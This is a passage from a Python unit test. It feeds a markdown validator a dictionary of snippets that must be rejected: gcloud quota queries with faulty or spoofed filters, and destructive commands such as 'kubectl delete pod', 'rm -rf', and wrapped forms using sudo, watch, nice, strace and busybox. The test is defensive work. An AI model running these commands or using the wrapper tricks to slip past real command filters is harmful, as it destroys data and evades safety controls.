            "quota_hardcoded_region_filter": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="metric=compute.googleapis.com/cpus_per_vm_family AND consumerQuotaLimits.quotaBuckets.dimensions.region=us-central1 AND consumerQuotaLimits.quotaBuckets.dimensions.vm_family=<FAMILY>"\n```',
            "quota_missing_vm_family_filter": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="metric=compute.googleapis.com/cpus_per_vm_family AND consumerQuotaLimits.quotaBuckets.dimensions.region=<region>"\n```',
            "quota_two_filters_one_fake": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="consumerQuotaLimits.quotaBuckets.dimensions.region=<region> AND consumerQuotaLimits.quotaBuckets.dimensions.vm_family=<FAMILY>" --filter="metric=*"\n```',
            "quota_or_filter_spoof": '```bash\ngcloud alpha services quota list --service=compute.googleapis.com --consumer=projects/"$PROFILE_TASK_PROJECT" --project "$PROFILE_TASK_PROJECT" --filter="consumerQuotaLimits.quotaBuckets.dimensions.region=<region> AND consumerQuotaLimits.quotaBuckets.dimensions.vm_family=<FAMILY> OR metric=compute.googleapis.com/cpus"\n```',
            "advice_hardcoded_sample_region": '```bash\ngcloud beta compute advice capacity --provisioning-model=SPOT --instance-selection-machine-types="<machine-types>" --target-distribution-shape=ANY --size=1 --region=europe-west4 --project "$PROFILE_TASK_PROJECT" --format="json"\n```',
            "text_prompt_kubectl": '```text\n$ kubectl delete pod foo\n```',
            "text_true_and_kubectl": '```text\ntrue && kubectl delete pod foo\n```',
            "text_rm_rf": '```text\nrm -rf /tmp/x\n```',
            "yaml_sudo_flag_cli": '```yaml\nrun: sudo -E kubectl delete pod foo\n```',
            "yaml_flow_list_cli": '```yaml\ncmd: [kubectl, delete, pod, foo]\n```',
            "inline_watch_wrapper": 'Run `watch kubectl delete pod foo`.',
            "inline_time_wrapper": 'Run `time kubectl delete pod foo`.',
            "inline_nice_wrapper": 'Run `nice kubectl delete pod foo`.',
            "inline_strace_wrapper": 'Run `strace kubectl delete pod foo`.',
            "inline_busybox_wrapper": 'Run `busybox sh -c id`.',
            "inline_crane_push": 'Run `crane push foo.tar gcr.io/p/img`.',
        }
        for name, snippet in bad_snippets.items():
            with self.subTest(name=name):
                errs = validate_markdown(base + "\n" + snippet + "\n")
                self.assertTrue(errs, f"expected {name} to be rejected, but validate_markdown returned []")


if __name__ == "__main__":
    unittest.main()
